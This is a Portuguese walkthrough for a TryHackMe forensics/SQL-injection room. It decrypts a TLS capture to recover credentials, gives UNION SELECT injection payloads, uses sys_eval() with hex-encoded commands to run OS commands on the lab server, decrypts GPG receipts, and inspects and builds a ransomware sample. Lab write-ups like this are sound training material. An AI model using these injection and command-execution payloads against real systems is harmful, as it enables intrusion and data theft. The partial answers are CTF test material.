# Sch3Ma D3Mon

Sala: [TryHack3M: Sch3Ma D3Mon](https://tryhackme.com/room/sch3mad3mon)

## Preparação: decifrar a captura TLS

Inicie a **Lab Machine** e baixe o arquivo de captura da tarefa 1. Extraia o ZIP. Ele contém um PCAPNG e um arquivo de chaves TLS (`ssl-key.log`). Com o Wireshark, configure **Edit > Preferences > Protocols > TLS > (Pre)-Master-Secret log filename** para apontar ao arquivo de chaves. O mesmo pode ser feito pelo terminal:

```bash
tshark -r mayh3Mmarket.pcapng \
  -o tls.keylog_file:./ssl-key.log \
  -Y 'http.request.method == "POST"' \
  -T fields -e frame.number -e http.request.uri
```

Inspecione os quadros de login com `-V` ou siga o fluxo HTTP/TLS no Wireshark. O corpo da requisição contém `uid` e `password`; use os valores extraídos da sua própria captura.

## Tarefa 1, pergunta 1 - What is the suspect’s username?

No fluxo de `POST` de autenticação decifrado com `ssl-key.log`, leia o parâmetro `uid` do corpo. Esse é o nome de usuário da conta suspeita.

Resposta: `lan...`

## Tarefa 1, pergunta 2 - What is the suspect’s password?

Na mesma requisição de login, leia o parâmetro `password` associado ao `uid` da pergunta 1. Preserve os caracteres da senha exatamente como aparecem na captura.

Resposta: `hrp...`

## Tarefa 1, pergunta 3 - What does RDBMS stand for?

Antes de explorar o formulário, consulte a definição de RDBMS no material conceitual da tarefa 2. Expanda as quatro letras, na ordem, para a expressão inglesa que descreve um sistema de gerenciamento de banco de dados relacional.

Resposta: `Rel...`

## Tarefa 1, pergunta 4 - What does CRUD stand for?

Na mesma tarefa conceitual, identifique as quatro operações básicas de registros em um banco de dados e escreva seus nomes em inglês, na ordem do acrônimo.

Resposta: `Cre...`

## Tarefa 1, pergunta 5 - What does SQL stand for?

Leia a expansão da sigla SQL no texto introdutório da tarefa 2 e copie a expressão inglesa completa usada para a linguagem de consulta.

Resposta: `Str...`

## Tarefa 1, pergunta 6 - What’s the hidden path?

Use as credenciais obtidas para entrar em `http://<IP_DA_SALA>:8000/login.php?msg=1`. No formulário de busca de produtos, teste uma aspa simples. A resposta denuncia a consulta SQL vulnerável. Determine o número de colunas com `ORDER BY` ou com uma sequência `UNION SELECT`; nesta instância, são cinco colunas:

```text
' UNION SELECT 1,2,3,4,5 -- //
```

O formulário envia o valor no campo `searchitem` para `searchproducts.php`. Liste as tabelas do banco atual e seus campos usando `information_schema`, exibindo os resultados em uma das colunas refletidas na página:

```sql
' UNION SELECT 1,table_name,3,4,5
  FROM information_schema.tables
  WHERE table_schema=database() -- //
```

Investigue a tabela de produtos que não aparecem na listagem normal. Seu registro revela o nome de uma segunda página de busca. Abra essa página antes de continuar.

O caminho dessa segunda página é a resposta da sexta pergunta.

Resposta: `os_...`

## Tarefa 1, pergunta 7 - What is the output of `pwd` when run via an SQL injection attack?

A página oculta recebe o parâmetro `user` por GET e também é vulnerável a `UNION SELECT` de cinco colunas. O banco MySQL disponibiliza a função `sys_eval()`, capaz de retornar a saída de um comando do sistema. Primeiro faça um teste inofensivo:

```text
<USUARIO_SUSPEITO>' UNION SELECT 1,sys_eval('pwd'),3,4,5 -- //
```

Substitua `<USUARIO_SUSPEITO>` pelo nome extraído da captura, envie o payload codificado na URL como valor de `user` e leia a segunda coluna renderizada. Para os próximos comandos, use `hex()` do Python para representar comandos que tenham aspas, barras ou outros caracteres especiais:

```python
comando = "id"
expressao = f"sys_eval(0x{comando.encode().hex()})"
usuario = input("Usuário identificado no PCAP: ")
payload = f"{usuario}' UNION SELECT 1,{expressao},3,4,5 -- //"
```

Leia na segunda coluna refletida a saída do teste `sys_eval('pwd')`; esse diretório é a resposta.

Resposta: `/va...`

## Tarefa 1, pergunta 8 - What is the malware’s location?

Enumere os campos da tabela de transações. Consulte número, endereço Bitcoin do remetente e valor; ordene pelo valor para localizar a venda mais alta:

```sql
' UNION SELECT 1,transaction_number,3,bcoin_sender_address,transaction_ammount
  FROM transactions ORDER BY transaction_ammount DESC -- //
```

Os recibos cifrados estão em `/home/receipts/<NUMERO>.txt.gpg`. O endereço do remetente correspondente é a senha GPG do recibo. Execute a decifragem pelo `sys_eval()` da página oculta, substituindo o número e o endereço pelos valores da linha escolhida:

```bash
gpg --batch --yes --pinentry-mode loopback \
  --passphrase '<ENDERECO_DO_REMETENTE>' \
  --decrypt /home/receipts/<NUMERO>.txt.gpg 2>/dev/null
```

O recibo da transação mais alta informa o caminho do malware. Confirme-o com `ls -la` antes de responder.

Resposta: `/ho...`

## Tarefa 1, pergunta 9 - What programming language was used to develop the malware?

No diretório do malware encontrado no recibo, leia `readme.txt`, `build.sh` e o arquivo fonte. A extensão do fonte e o compilador chamado pelo build identificam a linguagem:

```bash
ls -la /home/products/malware/4sale/<DIRETORIO_DA_AMOSTRA>
cat /home/products/malware/4sale/<DIRETORIO_DA_AMOSTRA>/readme.txt
cat /home/products/malware/4sale/<DIRETORIO_DA_AMOSTRA>/config.ini
```

Resposta: `n...`

## Tarefa 1, pergunta 10 - Reading the source code, what file type is added to the end of encrypted files?

No mesmo arquivo fonte, procure a rotina que cria o nome de saída dos arquivos cifrados. Leia a extensão concatenada ao nome original, incluindo o ponto.

Resposta: `.bo...`

## Tarefa 1, pergunta 11 - What is the flag that appears after compiling the defanged malware?

A nota do autor explica que `debug=true` impede o comportamento destrutivo. Verifique o caminho e as permissões antes de escrever. Use o acesso por `sys_eval()` para alterar **somente** o arquivo `config.ini` da Lab Machine. Depois execute `build.sh` no diretório da amostra e leia toda a saída. A mensagem `Build done.` é seguida da flag. Não execute a amostra cifradora fora do laboratório.


```bash
cd /home/products/malware/4sale/<DIRETORIO_DA_AMOSTRA>
printf 'debug=true' > config.ini
./build.sh 2>&1 | tail -12
```

Resposta: `THM{3FD...}`

## Arquivos auxiliares

Este guia não exige arquivos auxiliares do repositório.
